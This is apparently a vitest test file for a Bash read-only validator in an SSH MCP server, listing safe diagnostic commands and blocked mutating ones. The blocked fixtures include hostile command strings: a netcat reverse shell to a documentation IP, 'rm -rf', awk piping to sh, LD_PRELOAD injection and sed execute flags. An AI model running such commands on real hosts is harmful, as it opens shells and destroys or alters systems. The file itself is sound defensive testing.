import { McpDomainError } from '@ssh-mcp/mcp-kit/errors'
import { describe, expect, it } from 'vitest'

import { validateBashReadOnly, validateBashSyntax } from '../../src'

describe('validateBashReadOnly (tree-sitter-bash WASM AST)', () => {
  it.each([
    'uname -a && uptime && free -h && df -h',
    'ps aux | grep docker | head -n 10',
    'systemctl status ssh --no-pager',
    'systemctl list-units --type=service --state=running',
    'journalctl -u docker -n 50 --no-pager',
    'docker ps --format "{{.Names}}\t{{.Status}}"',
    'docker compose ps && docker logs --tail 20 app',
    'docker compose -f /opt/app/docker-compose.yml ps',
    'docker compose -f /opt/app/docker-compose.yml logs --tail 20',
    'docker stats --no-stream',
    'docker network ls && docker system df',
    'tailscale status && tailscale debug prefs',
    'ip -br addr && ip route',
    'sysctl net.ipv4.ip_forward',
    'find /var/log -maxdepth 2 -name "*.log" 2>/dev/null',
    'tail -n 20 /var/log/syslog',
    'sed -n "1,20p" /etc/os-release',
    "awk '{print $1, $2}' /proc/loadavg",
    "df -h | awk '$5+0 > 80 { print $0 }'",
    "ps aux | awk '$3 > 50 || $4 > 50 { print $11 }'",
    'sed -n "1,20p" /etc/weird.conf',
    'command -v docker && dpkg -l nginx && nc -zv 127.0.0.1 80',
    'curl -fsS http://127.0.0.1:8080/health',
    'ping -c 2 127.0.0.1',
    'git status && git log -n 5 --oneline',
    'git -C /opt/repo status',
    'crontab -l && lsb_release -a && getent hosts localhost && lsattr /etc/hosts',
    'env && hostnamectl status && timedatectl status && dmesg -T && sort /etc/hosts && xxd -l 64 /etc/hosts',
    'hostname -f && date -Iseconds && arp -an && route -n && tree -L 2 /etc && rg -i root /etc/passwd',
    'printf "%s\\n" ok && blkid && vmstat && vmstat 1 2 && iostat -xz 1 2 && sar 1 2',
    'ss -tulnp 2>&1 | head -n 20',
    'cat /etc/hostname > /dev/null'
  ])('allows safe read-only Bash command: %s', async (script) => {
    await expect(validateBashReadOnly(script)).resolves.toBe(script.trim())
  })

  it.each([
    'rm -rf /tmp/demo',
    'systemctl restart docker',
    'docker rm -f app',
    'docker exec -it app sh',
    'docker compose up -d',
    'docker logs -f app',
    'docker compose -f /opt/app/docker-compose.yml logs -f',
    'docker stats',
    'journalctl -f -u docker',
    'journalctl -fu docker',
    'journalctl --vacuum-time=1d',
    'tail -f /var/log/syslog',
    'tail -Fn 20 /var/log/syslog',
    'crontab -e',
    'crontab -r',
    'env rm -rf /tmp/x',
    'env sh -c id',
    'sort -o /etc/crontab /etc/hosts',
    'hostnamectl set-hostname pwned',
    'timedatectl set-ntp false',
    'dmesg -C',
    'dmesg -c',
    'git -c core.fsmonitor=id status',
    'git log --output=/tmp/out',
    'xxd /etc/hosts /tmp/out.txt',
    'rg --pre /bin/sh foo /etc/hosts',
    'arp -d 192.0.2.1',
    'arp -s 192.0.2.1 00:11:22:33:44:55',
    'route del default',
    'route add default gw 192.0.2.1',
    'hostname pwned',
    'hostname -F /tmp/name',
    'date -s 2020-01-01',
    'date --set=2020-01-01',
    'tree -o /tmp/out.txt /etc',
    'command rm -rf -v /tmp/x',
    'dpkg --purge nginx -l',
    'nc -z -e /bin/sh 192.0.2.1 4444',
    'iptables -L --flush',
    'curl -XPOST http://127.0.0.1:8080/api',
    'curl -o/tmp/out http://127.0.0.1:8080/file',
    'curl -dfoo http://127.0.0.1:8080/api',
    'sed -n "1e id" /etc/hosts',
    'sed "s#a#b#e" /etc/hosts',
    'sed "s/a/b/w/tmp/out" /etc/hosts',
    'awk -f/tmp/evil.awk /etc/hosts',
    'awk \'{ print "x" > "/tmp/out" }\' /etc/hosts',
    'awk \'{ print "x" | "sh" }\' /etc/hosts',
    'crontab -l /tmp/evil',
    'printf -v PATH /tmp',
    "printf -v 'a[$(id)]' 1",
    'blkid -w /etc/crontab',
    'sar -o /tmp/out 1 1',
    'vmstat 1',
    'iostat 1',
    'mpstat 1',
    'sar 1',
    'find /tmp -delete',
    'find /tmp -exec rm {} \\;',
    'sed -i "s/a/b/" /tmp/file',
    'awk \'BEGIN { system("id") }\'',
    'sysctl -w net.ipv4.ip_forward=1',
    'ip addr add 192.0.2.5/24 dev eth0',
    'tailscale set --advertise-routes=192.0.2.0/24',
    'curl -X POST http://127.0.0.1:8080/api -d "{}"',
    'curl -o /tmp/file http://127.0.0.1:8080/file',
    'echo hi > /tmp/out.txt',
    'echo hi >> /tmp/out.txt',
    'sudo docker ps',
    'bash -c "rm -rf /tmp/x"',
    'eval "ls"',
    'CMD=rm; $CMD /tmp/x',
    'r\\m /tmp/x',
    'LD_PRELOAD=/tmp/evil.so ls',
    'cat <(ls)',
    'f() { ls; }; f',
    'ping 127.0.0.1'
  ])('blocks mutating or unsafe Bash command: %s', async (script) => {
    await expect(validateBashReadOnly(script)).rejects.toThrow(McpDomainError)
  })

  it('rejects syntax errors and inline sudo in write syntax validation', async () => {
    await expect(validateBashReadOnly('if true; then echo hi')).rejects.toThrow(McpDomainError)
    await expect(validateBashSyntax('if true; then echo hi')).rejects.toThrow(McpDomainError)
    await expect(validateBashSyntax('sudo systemctl restart nginx')).rejects.toThrow(McpDomainError)
    await expect(validateBashSyntax('systemctl restart nginx')).resolves.toBe(
      'systemctl restart nginx'
    )
  })
})
